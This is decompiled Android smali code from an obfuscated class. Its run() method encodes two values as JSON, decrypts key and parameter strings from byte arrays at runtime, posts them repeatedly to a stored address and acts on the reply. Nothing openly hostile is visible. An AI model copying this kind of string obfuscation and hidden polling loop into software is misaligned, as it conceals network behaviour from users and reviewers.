.class public final LILil/iI丨LLL1/I1I/丨l丨$ILil;
.super Ljava/lang/Object;
.source "Utils.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = LILil/iI丨LLL1/I1I/丨l丨;->iI丨LLL1(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)I
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x9
    name = null
.end annotation


# instance fields
.field public final synthetic I1I:Ljava/lang/String;

.field public final synthetic IL1Iii:Ljava/lang/String;

.field public final synthetic ILil:Ljava/lang/String;


# direct methods
.method public constructor <init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V
    .locals 0

    .line 1
    iput-object p1, p0, LILil/iI丨LLL1/I1I/丨l丨$ILil;->IL1Iii:Ljava/lang/String;

    iput-object p2, p0, LILil/iI丨LLL1/I1I/丨l丨$ILil;->ILil:Ljava/lang/String;

    iput-object p3, p0, LILil/iI丨LLL1/I1I/丨l丨$ILil;->I1I:Ljava/lang/String;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 22

    move-object/from16 v0, p0

    .line 1
    :try_start_0
    new-instance v1, Lorg/json/JSONObject;

    invoke-direct {v1}, Lorg/json/JSONObject;-><init>()V

    const/4 v2, 0x1

    new-array v3, v2, [B

    const/16 v4, 0x5a

    const/4 v5, 0x0

    aput-byte v4, v3, v5

    const-string v6, "13ed0f"

    .line 2
    invoke-static {v3, v6}, LILil/IL1Iii;->IL1Iii([BLjava/lang/String;)Ljava/lang/String;

    move-result-object v3

    iget-object v6, v0, LILil/iI丨LLL1/I1I/丨l丨$ILil;->IL1Iii:Ljava/lang/String;

    invoke-virtual {v1, v3, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    new-array v3, v2, [B

    aput-byte v5, v3, v5

    const-string v6, "c4615a"

    .line 3
    invoke-static {v3, v6}, LILil/IL1Iii;->IL1Iii([BLjava/lang/String;)Ljava/lang/String;

    move-result-object v3

    iget-object v6, v0, LILil/iI丨LLL1/I1I/丨l丨$ILil;->ILil:Ljava/lang/String;

    invoke-virtual {v1, v3, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    const/4 v3, 0x0

    .line 4
    :goto_0
    iget-object v6, v0, LILil/iI丨LLL1/I1I/丨l丨$ILil;->I1I:Ljava/lang/String;

    .line 5
    invoke-virtual {v1}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object v7

    const/16 v8, 0x1e

    new-array v9, v8, [B

    const/16 v10, 0x56

    aput-byte v10, v9, v5

    const/16 v11, 0x16

    aput-byte v11, v9, v2

    const/4 v12, 0x2

    const/16 v13, 0x46

    aput-byte v13, v9, v12

    const/4 v12, 0x3

    const/16 v13, 0x5c

    aput-byte v13, v9, v12

    const/4 v12, 0x4

    aput-byte v4, v9, v12

    const/4 v12, 0x5

    const/16 v13, 0x55

    aput-byte v13, v9, v12

    const/4 v12, 0x6

    aput-byte v10, v9, v12

    const/16 v12, 0x12

    const/4 v14, 0x7

    aput-byte v12, v9, v14

    const/16 v15, 0x8

    const/16 v16, 0x5f

    aput-byte v16, v9, v15

    const/16 v17, 0x9

    aput-byte v16, v9, v17

    const/16 v17, 0x5d

    const/16 v4, 0xa

    aput-byte v17, v9, v4

    const/16 v18, 0xb

    const/16 v19, 0x19

    aput-byte v19, v9, v18

    const/16 v18, 0xc

    aput-byte v17, v9, v18

    const/16 v17, 0xd

    const/16 v18, 0x15

    aput-byte v18, v9, v17

    const/16 v17, 0x59

    const/16 v20, 0xe

    aput-byte v17, v9, v20

    const/16 v17, 0xf

    const/16 v21, 0x5e

    aput-byte v21, v9, v17

    const/16 v17, 0x10

    aput-byte v15, v9, v17

    const/16 v15, 0x11

    aput-byte v13, v9, v15

    aput-byte v16, v9, v12

    const/16 v12, 0x13

    aput-byte v14, v9, v12

    const/16 v13, 0x14

    const/16 v14, 0x44

    aput-byte v14, v9, v13

    const/16 v13, 0x43

    aput-byte v13, v9, v18

    aput-byte v10, v9, v11

    const/16 v11, 0x42

    const/16 v13, 0x17

    aput-byte v11, v9, v13

    const/16 v14, 0x18

    aput-byte v4, v9, v14

    aput-byte v12, v9, v19

    const/16 v12, 0x1a

    aput-byte v11, v9, v12

    const/16 v11, 0x1b

    aput-byte v10, v9, v11

    const/16 v10, 0x1c

    aput-byte v8, v9, v10

    const/16 v8, 0x1d

    aput-byte v20, v9, v8

    const-string v8, "7f6036"

    invoke-static {v9, v8}, LILil/IL1Iii;->IL1Iii([BLjava/lang/String;)Ljava/lang/String;

    move-result-object v8

    const-wide/16 v9, 0x1388

    invoke-static {v6, v7, v8, v9, v10}, Lcom/nx/assist/lua/LuaEngine;->httpPostDataEx(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;J)Ljava/lang/String;

    move-result-object v6

    .line 6
    new-instance v7, Lorg/json/JSONObject;

    invoke-direct {v7, v6}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    new-array v6, v2, [B

    aput-byte v13, v6, v5

    const-string v8, "c4253e"

    .line 7
    invoke-static {v6, v8}, LILil/IL1Iii;->IL1Iii([BLjava/lang/String;)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v7, v6}, Lorg/json/JSONObject;->getInt(Ljava/lang/String;)I

    move-result v6
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_2

    :try_start_1
    new-array v8, v2, [B

    const/16 v9, 0x41

    aput-byte v9, v8, v5

    const-string v9, "2807b4"

    .line 8
    invoke-static {v8, v9}, LILil/IL1Iii;->IL1Iii([BLjava/lang/String;)Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v7, v8}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v7
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    if-nez v3, :cond_0

    .line 9
    :try_start_2
    invoke-static {v7}, LILil/iI丨LLL1/I1I/丨l丨;->Ilil(Ljava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    :catch_0
    const/4 v3, 0x1

    goto :goto_1

    :catch_1
    nop

    :cond_0
    :goto_1
    if-ge v6, v4, :cond_1

    goto :goto_2

    :cond_1
    move v4, v6

    :goto_2
    mul-int/lit16 v4, v4, 0x3e8

    int-to-long v6, v4

    .line 10
    :try_start_3
    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_2

    const/16 v4, 0x5a

    goto/16 :goto_0

    :catch_2
    return-void
.end method
